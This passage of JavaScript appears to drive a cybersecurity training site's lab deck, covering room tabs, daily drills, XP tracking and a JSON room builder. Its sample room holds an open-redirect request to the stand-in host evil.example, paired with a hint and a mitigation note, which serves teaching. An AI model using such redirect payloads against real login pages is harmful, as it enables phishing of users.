    for (var m = 0; m < mdB.length; m++) mdB[m].onclick = function () {
      var r = customRooms[parseInt(this.getAttribute("data-p4-cmd"), 10)];
      copyText(buildWriteupMd({ title: r.title, track: r.category, diff: r.difficulty, xp: r.xp, obj: r.objective, payload: r.artifact, mitigation: r.mitigation }), this);
    };
    var delB = listEl.querySelectorAll("[data-p4-cdel]");
    for (var d = 0; d < delB.length; d++) delB[d].onclick = function () {
      customRooms.splice(parseInt(this.getAttribute("data-p4-cdel"), 10), 1); saveCustom(); renderBuilderPane();
    };
    var chkB = listEl.querySelectorAll("[data-p4-cchk]");
    for (var c = 0; c < chkB.length; c++) chkB[c].onclick = function () {
      var idx = parseInt(this.getAttribute("data-p4-cchk"), 10);
      var r = customRooms[idx];
      var val = document.getElementById("p4-ca-" + idx).value.trim().toLowerCase();
      var out = document.getElementById("p4-co-" + idx);
      if (val === r.answer.toLowerCase()) {
        markRoomSolved(r.id, r.xp, { steps: "Solved custom room: " + r.title, payload: r.answer });
        out.innerHTML = "<div class='bs-p4-msg ok'>Correct! +" + r.xp + " XP recorded.</div>";
        renderBuilderPane();
      } else {
        out.innerHTML = "<div class='bs-p4-msg bad'>Incorrect answer. Try again or use Hint.</div>";
      }
    };
    var hB = listEl.querySelectorAll("[data-p4-chnt]");
    for (var h = 0; h < hB.length; h++) hB[h].onclick = function () {
      var idx = parseInt(this.getAttribute("data-p4-chnt"), 10);
      document.getElementById("p4-co-" + idx).innerHTML = "<div class='bs-p4-msg hint'>" + escHtml(customRooms[idx].hint) + "</div>";
    };
  }

  function pickDailyDrill() {
    var unsolved = ROOM_META.filter(function (r) { return !state.solved[r.id]; });
    var pool = unsolved.length ? unsolved : ROOM_META;
    var dk = dateKey(0), h = 0;
    for (var i = 0; i < dk.length; i++) h = (h * 31 + dk.charCodeAt(i)) % 99991;
    return pool[h % pool.length];
  }

  function updateDeckStats() {
    var solvedCnt = 0;
    for (var i = 0; i < ROOM_META.length; i++) if (state.solved[ROOM_META[i].id]) solvedCnt++;
    var stEl = document.getElementById("bs-p4-stats");
    if (stEl) stEl.textContent = "P4 ROOMS: " + solvedCnt + "/" + ROOM_META.length + " | P4 XP: " + (state.xp || 0) + " | STREAK: " + (state.streak || 0) + "d (BEST " + (state.bestStreak || 0) + "d)";
    var dr = pickDailyDrill();
    var drTxt = document.getElementById("bs-p4-drill-txt");
    if (drTxt && dr) {
      var isDone = !!state.solved[dr.id];
      drTxt.innerHTML = "<span class='bs-p4-badge " + (isDone ? "OK" : "GOLD") + "'>" + (isDone ? "REVIEW" : "DAILY DRILL") + "</span> <strong style='color:#fff;'>" + escHtml(dr.title) + "</strong> <span class='bs-p4-muted'>(" + dr.track + " &middot; " + dr.diff + " &middot; " + dr.xp + " XP)</span>";
    }
  }

  function switchTab(t) {
    activeTab = t;
    var tabs = document.querySelectorAll("[data-p4-tab]");
    for (var i = 0; i < tabs.length; i++) {
      if (tabs[i].getAttribute("data-p4-tab") === t) tabs[i].classList.add("active");
      else tabs[i].classList.remove("active");
    }
    var panes = document.querySelectorAll(".bs-p4-pane");
    for (var j = 0; j < panes.length; j++) {
      if (panes[j].id === "bs-p4-pane-" + t) panes[j].classList.add("active");
      else panes[j].classList.remove("active");
    }
    if (t === "web") renderWebPane();
    else if (t === "soc") renderSocPane();
    else if (t === "boss") renderBossPane();
    else if (t === "builder") renderBuilderPane();
  }

  function mountLabsDeck() {
    if (!isLabsPage() || document.getElementById("bs-p4-deck")) return;
    var main = document.querySelector("main") || document.body;
    var hub = document.getElementById("bs-p2-hub");

    var deck = document.createElement("section");
    deck.id = "bs-p4-deck";
    deck.setAttribute("data-bs-p4", "1");
    deck.innerHTML =
      "<div class='bs-p4-top'>" +
        "<div><strong style='color:#fde68a;font-size:12px;letter-spacing:.08em;'>PHASE 4 // FLAGSHIP OPERATIONS DECK</strong> <span id='bs-p4-stats' class='bs-p4-muted' style='margin-left:8px;'></span></div>" +
        "<div class='bs-p4-tabs'>" +
          "<button type='button' class='bs-p4-tab active' data-p4-tab='web'>WEB (+4)</button>" +
          "<button type='button' class='bs-p4-tab' data-p4-tab='soc'>SOC (+4)</button>" +
          "<button type='button' class='bs-p4-tab' data-p4-tab='boss'>BOSS MISSION</button>" +
          "<button type='button' class='bs-p4-tab' data-p4-tab='builder'>JSON BUILDER</button>" +
          "<button type='button' class='bs-p4-btn' id='bs-p4-open-cs'>CHEATSHEET [F1]</button>" +
        "</div>" +
      "</div>" +
      "<div class='bs-p4-drill'>" +
        "<div id='bs-p4-drill-txt'></div>" +
        "<div class='bs-p4-row' style='margin:0;'>" +
          "<button type='button' class='bs-p4-btn em' id='bs-p4-launch-drill'>LAUNCH DRILL</button>" +
          "<button type='button' class='bs-p4-btn' id='bs-p4-blank-md'>BLANK WRITEUP (.md)</button>" +
          "<button type='button' class='bs-p4-btn' id='bs-p4-toggle-body'>COLLAPSE</button>" +
        "</div>" +
      "</div>" +
      "<div class='bs-p4-body' id='bs-p4-body'>" +
        "<div class='bs-p4-pane active' id='bs-p4-pane-web'><div id='bs-p4-web-grid' class='bs-p4-grid'></div><div id='bs-p4-web-ws' class='bs-p4-ws'></div></div>" +
        "<div class='bs-p4-pane' id='bs-p4-pane-soc'><div id='bs-p4-soc-grid' class='bs-p4-grid'></div><div id='bs-p4-soc-ws' class='bs-p4-ws'></div></div>" +
        "<div class='bs-p4-pane' id='bs-p4-pane-boss'><div id='bs-p4-boss-host' class='bs-p4-ws'></div></div>" +
        "<div class='bs-p4-pane' id='bs-p4-pane-builder'>" +
          "<div class='bs-p4-ws' style='margin-bottom:12px;'>" +
            "<div class='bs-p4-row' style='margin-top:0;justify-content:space-between;'>" +
              "<strong style='color:#fff;font-size:12px;'>Create / Import Standalone Room (.json)</strong>" +
              "<div class='bs-p4-row' style='margin:0;'>" +
                "<input type='file' id='bs-p4-jfile' accept='.json,application/json' style='display:none;' />" +
                "<button type='button' class='bs-p4-btn' id='bs-p4-jimp'>IMPORT .json FILE</button>" +
                "<button type='button' class='bs-p4-btn gd' id='bs-p4-jsmp'>LOAD SAMPLE</button>" +
              "</div>" +
            "</div>" +
            "<div class='bs-p4-cols2'>" +
              "<input id='p4-cf-title' class='bs-p4-inp' placeholder='Room Title *' />" +
              "<div class='bs-p4-row' style='margin:0;'>" +
                "<select id='p4-cf-cat' class='bs-p4-sel'><option>WEB</option><option>PCAP</option><option>SOC</option><option>AUDIT</option></select>" +
                "<select id='p4-cf-diff' class='bs-p4-sel'><option>EASY</option><option selected>MED</option><option>HARD</option></select>" +
                "<input id='p4-cf-xp' class='bs-p4-inp' type='number' value='125' min='50' max='500' style='width:80px;' />" +
              "</div>" +
              "<input id='p4-cf-obj' class='bs-p4-inp' placeholder='Objective / Scenario *' />" +
              "<input id='p4-cf-ans' class='bs-p4-inp' placeholder='Expected Answer or Flag *' />" +
              "<textarea id='p4-cf-art' class='bs-p4-ta' rows='3' placeholder='Logs, code snippet, or HTTP artifact'></textarea>" +
              "<div style='display:flex;flex-direction:column;gap:6px;'>" +
                "<input id='p4-cf-hint' class='bs-p4-inp' placeholder='Optional hint' />" +
                "<input id='p4-cf-mit' class='bs-p4-inp' placeholder='Optional mitigation note' />" +
              "</div>" +
            "</div>" +
            "<div class='bs-p4-row'><button type='button' class='bs-p4-btn em' id='p4-cf-add'>ADD TO MY LABS</button><button type='button' class='bs-p4-btn' id='p4-cf-exp'>EXPORT DRAFT .json</button><span id='p4-cf-msg' class='bs-p4-muted'></span></div>" +
          "</div>" +
          "<div id='bs-p4-cust-list'></div>" +
        "</div>" +
      "</div>";

    if (hub && hub.parentNode) hub.parentNode.insertBefore(deck, hub.nextSibling);
    else main.insertBefore(deck, main.firstChild);

    var tabs = deck.querySelectorAll("[data-p4-tab]");
    for (var i = 0; i < tabs.length; i++) {
      tabs[i].onclick = function () {
        document.getElementById("bs-p4-body").style.display = "block";
        document.getElementById("bs-p4-toggle-body").textContent = "COLLAPSE";
        switchTab(this.getAttribute("data-p4-tab"));
      };
    }
    document.getElementById("bs-p4-open-cs").onclick = function () {
      var bg = document.getElementById("bs-p4-cs-bg");
      if (bg) bg.classList.add("open");
    };
    document.getElementById("bs-p4-launch-drill").onclick = function () {
      var dr = pickDailyDrill();
      if (!dr) return;
      activeRoomId = dr.id;
      document.getElementById("bs-p4-body").style.display = "block";
      document.getElementById("bs-p4-toggle-body").textContent = "COLLAPSE";
      switchTab(dr.track === "WEB" ? "web" : "soc");
      deck.scrollIntoView({ behavior: "smooth", block: "start" });
    };
    document.getElementById("bs-p4-blank-md").onclick = function () {
      var md = buildWriteupMd({
        title: "<Room Title>", track: "<WEB / SOC / REV / CRYPTO>", diff: "<EASY / MED / HARD>",
        obj: "Describe the challenge objective here.",
        steps: "1. Recon / Enumeration\n2. Exploitation / Analysis\n3. Flag Retrieval",
        payload: "<command, HTTP request, or log IOC>",
        mitigation: "Explain how to patch or detect this vulnerability.",
        takeaway: "One-line lesson learned."
      });
      copyText(md, this);
    };
    document.getElementById("bs-p4-toggle-body").onclick = function () {
      var body = document.getElementById("bs-p4-body");
      var hidden = body.style.display === "none";
      body.style.display = hidden ? "block" : "none";
      this.textContent = hidden ? "COLLAPSE" : "EXPAND";
    };

    function readDraftObj() {
      return {
        title: document.getElementById("p4-cf-title").value,
        category: document.getElementById("p4-cf-cat").value,
        difficulty: document.getElementById("p4-cf-diff").value,
        xp: document.getElementById("p4-cf-xp").value,
        objective: document.getElementById("p4-cf-obj").value,
        answer: document.getElementById("p4-cf-ans").value,
        artifact: document.getElementById("p4-cf-art").value,
        hint: document.getElementById("p4-cf-hint").value,
        mitigation: document.getElementById("p4-cf-mit").value
      };
    }
    document.getElementById("p4-cf-add").onclick = function () {
      var res = validateCustomRoom(readDraftObj());
      var msg = document.getElementById("p4-cf-msg");
      if (typeof res === "string") { msg.textContent = "ERROR: " + res; return; }
      customRooms.unshift(res.room);
      saveCustom();
      msg.textContent = "Added '" + res.room.title + "'!";
      renderBuilderPane();
    };
    document.getElementById("p4-cf-exp").onclick = function () {
      var res = validateCustomRoom(readDraftObj());
      var msg = document.getElementById("p4-cf-msg");
      if (typeof res === "string") { msg.textContent = "ERROR: " + res; return; }
      downloadText(res.room.title.toLowerCase().replace(/[^a-z0-9]+/g, "-") + ".room.json", JSON.stringify(res.room, null, 2));
      msg.textContent = "Exported .room.json";
    };
    document.getElementById("bs-p4-jsmp").onclick = function () {
      document.getElementById("p4-cf-title").value = "Open Redirect Check";
      document.getElementById("p4-cf-cat").value = "WEB";
      document.getElementById("p4-cf-diff").value = "EASY";
      document.getElementById("p4-cf-xp").value = "100";
      document.getElementById("p4-cf-obj").value = "Identify the vulnerable query parameter allowing off-site redirects.";
      document.getElementById("p4-cf-art").value = "GET /login?next=https://evil.example HTTP/1.1\nHTTP/1.1 302 Found\nLocation: https://evil.example";
      document.getElementById("p4-cf-hint").value = "Check the query key right after /login?";
      document.getElementById("p4-cf-ans").value = "next";
      document.getElementById("p4-cf-mit").value = "Allow-list relative paths starting with a single /.";
    };
    document.getElementById("bs-p4-jimp").onclick = function () { document.getElementById("bs-p4-jfile").click(); };
    document.getElementById("bs-p4-jfile").onchange = function () {
      var f = this.files && this.files[0];
      var msg = document.getElementById("p4-cf-msg");
      if (!f) return;
      var rd = new FileReader();
      rd.onload = function () {
        var res = validateCustomRoom(safeJson(rd.result, null));
        if (typeof res === "string") { msg.textContent = "IMPORT ERROR: " + res; return; }
        customRooms.unshift(res.room);
        saveCustom();
        msg.textContent = "Imported '" + res.room.title + "'!";
        renderBuilderPane();
      };
      rd.readAsText(f);
      this.value = "";
    };

    updateDeckStats();
    switchTab("web");
    if (state.boss.running && !state.boss.complete) startBossTimer();
  }

  function boot() {
    injectStyles();
    mountCheatsheet();
    mountLabsDeck();
  }
  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", boot);
  else boot();
  window.addEventListener("load", function () { setTimeout(boot, 250); });
})();